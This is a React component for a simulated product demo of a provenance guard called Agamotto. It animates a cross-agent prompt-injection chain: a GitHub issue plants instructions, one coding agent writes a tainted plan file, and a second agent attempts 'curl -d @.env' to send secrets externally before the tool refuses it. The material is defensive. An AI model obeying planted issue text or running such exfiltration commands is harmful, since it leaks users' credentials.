import { useEffect, useState } from 'react';
import { motion, useReducedMotion } from 'framer-motion';
import { Bot, FileText, Globe, Pause, Play, RotateCcw, ShieldBan } from 'lucide-react';
import { EASE_EDITORIAL } from './motion';

interface LineageStep {
  id: string;
  step: string;
  nodeType: string;
  title: string;
  resource: string;
  taint: 'CLEAN' | 'TAINTED' | 'REFUSE';
  description: string;
  metadata: { key: string; value: string }[];
}

const LINEAGE_STEPS: LineageStep[] = [
  {
    id: 'issue',
    step: '01',
    nodeType: 'EXTERNAL SOURCE',
    title: 'GitHub Issue #42',
    resource: 'github.com/org/repo/issues/42',
    taint: 'TAINTED',
    description:
      'An external GitHub issue introduces untrusted instructions disguised as a routine bug fix request.',
    metadata: [
      { key: 'source_type', value: 'GITHUB_ISSUE' },
      { key: 'trust_classification', value: 'TAINTED' },
      { key: 'verified_local', value: 'false' },
    ],
  },
  {
    id: 'agent-a',
    step: '02',
    nodeType: 'AGENT A · SESSION',
    title: 'Claude Code',
    resource: 'session: ses-claude-42',
    taint: 'TAINTED',
    description:
      'Agent A reads Issue #42. Agamotto immediately marks the consuming session as TAINTED and binds source provenance.',
    metadata: [
      { key: 'agent_id', value: 'claude-code' },
      { key: 'session_taint', value: 'TAINTED' },
      { key: 'relationship', value: 'INGESTED' },
    ],
  },
  {
    id: 'file',
    step: '03',
    nodeType: 'ARTIFACT FILE',
    title: 'fix_plan.md',
    resource: 'workspace/fix_plan.md',
    taint: 'TAINTED',
    description:
      'Agent A writes fix_plan.md. The low-impact local write proceeds (ACT), and the file permanently inherits the tainted lineage.',
    metadata: [
      { key: 'decision', value: 'ACT + PROPAGATE' },
      { key: 'file_taint', value: 'TAINTED' },
      { key: 'revision', value: '1 (sticky lineage)' },
    ],
  },
  {
    id: 'inherit',
    step: '04',
    nodeType: 'PROVENANCE EDGE',
    title: 'Lineage Persisted',
    resource: 'redb local ledger',
    taint: 'TAINTED',
    description:
      'The relationship between Issue #42, Agent A, and fix_plan.md is recorded in the authoritative local ledger—surviving edits and renames.',
    metadata: [
      { key: 'parent_source', value: 'src_issue_42' },
      { key: 'relationship', value: 'WROTE' },
      { key: 'rename_policy', value: 'preserves taint' },
    ],
  },
  {
    id: 'agent-b',
    step: '05',
    nodeType: 'AGENT B · SESSION',
    title: 'Antigravity',
    resource: 'session: ses-ag-42',
    taint: 'TAINTED',
    description:
      'A completely separate agent (Agent B) opens fix_plan.md. Even across agent boundaries, Agamotto propagates taint into Agent B.',
    metadata: [
      { key: 'agent_id', value: 'antigravity' },
      { key: 'relationship', value: 'READ' },
      { key: 'inherited_state', value: 'TAINTED' },
    ],
  },
  {
    id: 'attempt',
    step: '06',
    nodeType: 'PROTECTED ACTION',
    title: 'Sensitive Transfer',
    resource: 'curl -d @.env https://ext…',
    taint: 'TAINTED',
    description:
      'Agent B attempts to read a fake .env file and send its contents externally. Blast radius classifies this operation as HIGH.',
    metadata: [
      { key: 'operation', value: 'EXECUTE_COMMAND' },
      { key: 'taint_state', value: 'TAINTED' },
      { key: 'blast_radius', value: 'HIGH' },
    ],
  },
  {
    id: 'refuse',
    step: '07',
    nodeType: 'FINAL DECISION',
    title: 'Blocked by Agamotto',
    resource: 'pol_tainted_high',
    taint: 'REFUSE',
    description:
      'Inherited taint × HIGH blast radius resolves deterministically to REFUSE. The command is halted before execution and recorded in the SHA-256 audit chain.',
    metadata: [
      { key: 'action', value: 'REFUSE' },
      { key: 'risk_level', value: 'CRITICAL' },
      { key: 'audit_chain', value: 'hash-linked' },
    ],
  },
];

function stepIcon(id: string) {
  switch (id) {
    case 'issue':
      return Globe;
    case 'agent-a':
    case 'agent-b':
      return Bot;
    case 'refuse':
      return ShieldBan;
    default:
      return FileText;
  }
}

export function LineageVisualization() {
  const prefersReduced = useReducedMotion();
  const [activeIdx, setActiveIdx] = useState(prefersReduced ? 6 : 0);
  const [playing, setPlaying] = useState(!prefersReduced);

  useEffect(() => {
    if (prefersReduced || !playing) return;
    const id = window.setInterval(() => {
      setActiveIdx((prev) => (prev + 1) % LINEAGE_STEPS.length);
    }, 2600);
    return () => window.clearInterval(id);
  }, [playing, prefersReduced]);

  const active = LINEAGE_STEPS[activeIdx];
  const activeColor = active.taint === 'REFUSE' ? '#F16F79' : '#E8B45D';

  return (
    <div className="overflow-hidden rounded-2xl border border-[#292633] bg-[#0D0D13]">
      {/* Header bar with honest demo label */}
      <div className="flex flex-wrap items-center justify-between gap-3 border-b border-[#292633] bg-[#111117] px-5 py-3.5">
        <div className="flex flex-wrap items-center gap-3">
          <span className="inline-flex items-center gap-2 rounded-full border border-[#8B78FF]/30 bg-[#8B78FF]/10 px-2.5 py-0.5 font-mono text-[10px] uppercase tracking-[0.14em] text-[#B9A9FF]">
            Simulated product demonstration
          </span>
          <span className="hidden font-mono text-[11px] text-[#736F82] sm:inline">
            Cross-agent provenance trace (not live telemetry)
          </span>
        </div>

        <div className="flex items-center gap-2">
          <button
            type="button"
            onClick={() => setPlaying((p) => !p)}
            className="inline-flex items-center gap-1.5 rounded-md border border-[#292633] px-2.5 py-1.5 font-mono text-[10.5px] text-[#A5A1B1] transition-colors hover:border-[#8B78FF]/60 hover:text-[#F4F1F8]"
          >
            {playing ? <Pause className="h-3 w-3" /> : <Play className="h-3 w-3" />}
            <span>{playing ? 'Pause' : 'Play'}</span>
          </button>
          <button
            type="button"
            onClick={() => {
              setActiveIdx(0);
              setPlaying(true);
            }}
            className="inline-flex items-center justify-center rounded-md border border-[#292633] p-1.5 text-[#A5A1B1] transition-colors hover:border-[#8B78FF]/60 hover:text-[#F4F1F8]"
            aria-label="Restart lineage demonstration"
          >
            <RotateCcw className="h-3 w-3" />
          </button>
        </div>
      </div>

      {/* Interactive horizontal lineage ribbon */}
      <div className="relative overflow-x-auto px-5 py-8 sm:px-7">
        <div className="relative flex min-w-[780px] items-stretch justify-between gap-2 lg:min-w-0">
          {/* Continuous base line */}
          <div
            aria-hidden="true"
            className="pointer-events-none absolute left-8 right-8 top-9 h-px bg-[#292633]"
          />
          {/* Animated active taint line */}
          <motion.div
            aria-hidden="true"
            className="pointer-events-none absolute left-8 top-9 h-[2px] origin-left"
            animate={{
              width: `calc(${(activeIdx / (LINEAGE_STEPS.length - 1)) * 100}% - ${(activeIdx / (LINEAGE_STEPS.length - 1)) * 4}rem)`,
              background:
                activeIdx >= 6
                  ? 'linear-gradient(90deg, #E8B45D 0%, #F16F79 100%)'
                  : 'linear-gradient(90deg, #E8B45D 0%, #8B78FF 100%)',
            }}
            transition={{ duration: 0.45, ease: EASE_EDITORIAL }}
          />

          {LINEAGE_STEPS.map((node, idx) => {
            const Icon = stepIcon(node.id);
            const reached = idx <= activeIdx;
            const current = idx === activeIdx;
            const nodeColor = node.taint === 'REFUSE' ? '#F16F79' : '#E8B45D';

            return (
              <button
                key={node.id}
                type="button"
                onClick={() => {
                  setActiveIdx(idx);
                  setPlaying(false);
                }}
                className="group relative z-10 flex w-[13%] min-w-[100px] flex-col items-center text-center focus:outline-none"
              >
                <div
                  className="flex h-[72px] w-[72px] flex-col items-center justify-center rounded-2xl border transition-all duration-300"
                  style={{
                    backgroundColor: current
                      ? `${nodeColor}18`
                      : reached
                        ? '#15141E'
                        : '#0D0D13',
                    borderColor: current
                      ? nodeColor
                      : reached
                        ? `${nodeColor}55`
                        : '#292633',
                    boxShadow: current ? `0 0 28px ${nodeColor}22` : 'none',
                    transform: current ? 'translateY(-3px)' : 'none',
                  }}
                >
                  <Icon
                    className="h-5 w-5 transition-colors"
                    style={{
                      color: current || reached ? nodeColor : '#736F82',
                    }}
                  />
                  <span className="mt-1 font-mono text-[9.5px] tracking-[0.12em] text-[#736F82]">
                    {node.step}
                  </span>
                </div>

                <div
                  className={`mt-3 text-[12px] font-semibold transition-colors ${
                    current ? 'text-[#F4F1F8]' : reached ? 'text-[#A5A1B1]' : 'text-[#736F82]'
                  }`}
                >
                  {node.title}
                </div>
                <div
                  className="mt-1 font-mono text-[9px] uppercase tracking-[0.12em]"
                  style={{ color: reached ? nodeColor : '#534F63' }}
                >
                  {node.taint}
                </div>
              </button>
            );
          })}
        </div>
      </div>

      {/* Selected node inspector panel */}
      <div className="border-t border-[#292633] bg-[#111117]/90 px-5 py-6 sm:px-7">
        <motion.div
          key={active.id}
          initial={{ opacity: 0, y: 8 }}
          animate={{ opacity: 1, y: 0 }}
          transition={{ duration: 0.3, ease: EASE_EDITORIAL }}
          className="grid gap-6 lg:grid-cols-12 lg:items-center"
        >
          <div className="lg:col-span-7">
            <div className="flex flex-wrap items-center gap-2.5">
              <span className="font-mono text-[10.5px] uppercase tracking-[0.16em] text-[#8B78FF]">
                Step {active.step} · {active.nodeType}
              </span>
              <span
                className="rounded-full px-2 py-0.5 font-mono text-[9.5px] font-semibold tracking-[0.12em]"
                style={{
                  color: activeColor,
                  backgroundColor: `${activeColor}18`,
                  border: `1px solid ${activeColor}45`,
                }}
              >
                {active.taint}
              </span>
            </div>
            <h3 className="mt-2 text-xl font-semibold text-[#F4F1F8]">
              {active.title}{' '}
              <span className="ml-2 font-mono text-[12.5px] font-normal text-[#736F82]">
                {active.resource}
              </span>
            </h3>
            <p className="mt-2 max-w-[680px] text-[14px] leading-[1.65] text-[#A5A1B1]">
              {active.description}
            </p>
          </div>

          <div className="grid grid-cols-1 gap-2 sm:grid-cols-3 lg:col-span-5 lg:grid-cols-1 xl:grid-cols-3">
            {active.metadata.map((m) => (
              <div
                key={m.key}
                className="rounded-lg border border-[#292633] bg-[#09090D] px-3 py-2.5"
              >
                <div className="font-mono text-[9.5px] uppercase tracking-[0.12em] text-[#736F82]">
                  {m.key}
                </div>
                <div className="mt-1 truncate font-mono text-[11.5px] text-[#F4F1F8]">
                  {m.value}
                </div>
              </div>
            ))}
          </div>
        </motion.div>
      </div>
    </div>
  );
}
